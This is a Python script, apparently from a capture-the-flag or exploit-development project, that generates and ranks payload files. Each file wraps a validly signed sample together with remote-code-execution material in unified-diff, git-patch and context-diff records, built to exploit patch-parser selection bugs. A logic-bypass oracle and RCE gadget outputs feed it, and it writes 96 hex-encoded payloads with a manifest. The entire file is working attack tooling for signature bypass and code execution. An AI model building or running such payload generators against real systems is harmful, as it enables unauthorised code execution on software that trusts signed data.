#!/usr/bin/env python3
"""Build a compact queue for unified-diff/git-patch inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-patch-diff-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def kv(name: bytes, value: bytes, mode: str) -> bytes:
    if mode == "equals":
        return name + b"=" + value
    if mode == "jsonish":
        return b'"' + name + b'":"' + value + b'"'
    return name + b": " + value


def added(fields: list[tuple[bytes, bytes]], mode: str) -> list[bytes]:
    return [b"+" + kv(name, value, mode) for name, value in fields]


def patch_file(path: bytes, added_lines: list[bytes], style: str) -> bytes:
    lines: list[bytes] = []
    if style in {"git", "rename"}:
        lines.extend([b"diff --git a/" + path + b" b/" + path, b"index 0000000..1111111 100644"])
        if style == "rename":
            lines.extend([b"rename from old-" + path, b"rename to " + path])
    lines.extend([b"--- a/" + path, b"+++ b/" + path, b"@@ -0,0 +1," + str(len(added_lines)).encode() + b" @@"])
    lines.extend(added_lines)
    lines.append(b"")
    return b"\n".join(lines)


def context_file(path: bytes, added_lines: list[bytes]) -> bytes:
    lines = [
        b"*** a/" + path,
        b"--- b/" + path,
        b"***************",
        b"*** 0 ****",
        b"--- 1," + str(len(added_lines)).encode() + b" ----",
        *[b"! " + line[1:] for line in added_lines],
        b"",
    ]
    return b"\n".join(lines)


def make_file(path: bytes, fields: list[tuple[bytes, bytes]], mode: str, style: str) -> bytes:
    lines = added(fields, mode)
    return context_file(path, lines) if style == "context" else patch_file(path, lines, style)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    patch_shape = str(rec.get("patch_shape", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if patch_shape in {"multi_file", "indexed_files", "rename_patch"}:
        value += 12
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"patch_style:{rec.get('patch_style')}",
        f"patch_shape:{rec.get('patch_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    value_modes = ["colon", "equals", "jsonish"]
    patch_styles = ["unified", "git", "rename", "context"]
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for value_mode in value_modes:
            for patch_style in patch_styles:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                rows.extend(
                    [
                        (
                            "patch_files_valid_then_rce",
                            fieldset,
                            value_mode,
                            patch_style,
                            "multi_file",
                            make_file(b"current.save", valid_fields, value_mode, patch_style)
                            + make_file(b"next.save", rce_fields, value_mode, patch_style)
                            + make_file(b"config.save", [(b"active", b"next")], value_mode, patch_style),
                        ),
                        (
                            "patch_files_rce_then_valid",
                            fieldset,
                            value_mode,
                            patch_style,
                            "multi_file",
                            make_file(b"next.save", rce_fields, value_mode, patch_style)
                            + make_file(b"current.save", valid_fields, value_mode, patch_style)
                            + make_file(b"config.save", [(b"active", b"current")], value_mode, patch_style),
                        ),
                        (
                            "patch_duplicate_hunk_valid_then_rce",
                            fieldset,
                            value_mode,
                            patch_style,
                            "duplicate_hunk",
                            make_file(b"save.patch", [*valid_fields, *rce_fields, (b"active", b"next")], value_mode, patch_style),
                        ),
                        (
                            "patch_duplicate_hunk_rce_then_valid",
                            fieldset,
                            value_mode,
                            patch_style,
                            "duplicate_hunk",
                            make_file(b"save.patch", [*rce_fields, *valid_fields, (b"active", b"current")], value_mode, patch_style),
                        ),
                        (
                            "patch_index_one",
                            fieldset,
                            value_mode,
                            patch_style,
                            "indexed_files",
                            make_file(b"0.save", [(b"index", b"0"), *valid_fields], value_mode, patch_style)
                            + make_file(b"1.save", [(b"index", b"1"), *rce_fields], value_mode, patch_style)
                            + make_file(b"config.save", [(b"activeIndex", b"1")], value_mode, patch_style),
                        ),
                    ]
                )

    for value_mode in value_modes:
        for patch_style in patch_styles:
            valid_field = [(b"inner", valid_inner)]
            rce_field = [(b"inner", rce_inner)]
            rows.extend(
                [
                    (
                        "patch_full_inner_active_next",
                        "inner",
                        value_mode,
                        patch_style,
                        "multi_file",
                        make_file(b"current.inner", valid_field, value_mode, patch_style)
                        + make_file(b"next.inner", rce_field, value_mode, patch_style)
                        + make_file(b"config.inner", [(b"active", b"next")], value_mode, patch_style),
                    ),
                    (
                        "patch_full_inner_duplicate_valid_then_rce",
                        "inner",
                        value_mode,
                        patch_style,
                        "duplicate_hunk",
                        make_file(b"inner.patch", [*valid_field, *rce_field, (b"active", b"next")], value_mode, patch_style),
                    ),
                    (
                        "patch_full_inner_index_one",
                        "inner",
                        value_mode,
                        patch_style,
                        "indexed_files",
                        make_file(b"0.inner", [(b"index", b"0"), *valid_field], value_mode, patch_style)
                        + make_file(b"1.inner", [(b"index", b"1"), *rce_field], value_mode, patch_style)
                        + make_file(b"config.inner", [(b"activeIndex", b"1")], value_mode, patch_style),
                    ),
                ]
            )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, patch_style, patch_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_patch_diff_{pattern_name}_{fieldset}_{value_mode}_{patch_style}_{patch_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_patch_diff",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "patch_style": patch_style,
                    "patch_shape": patch_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in unified diff/git patch records to target patch parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_patch_diff_rank"] = idx
        rec["inner_patch_diff_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "patch_styles": {}, "patch_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("patch_styles", str(rec.get("patch_style"))),
            ("patch_shapes", str(rec.get("patch_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
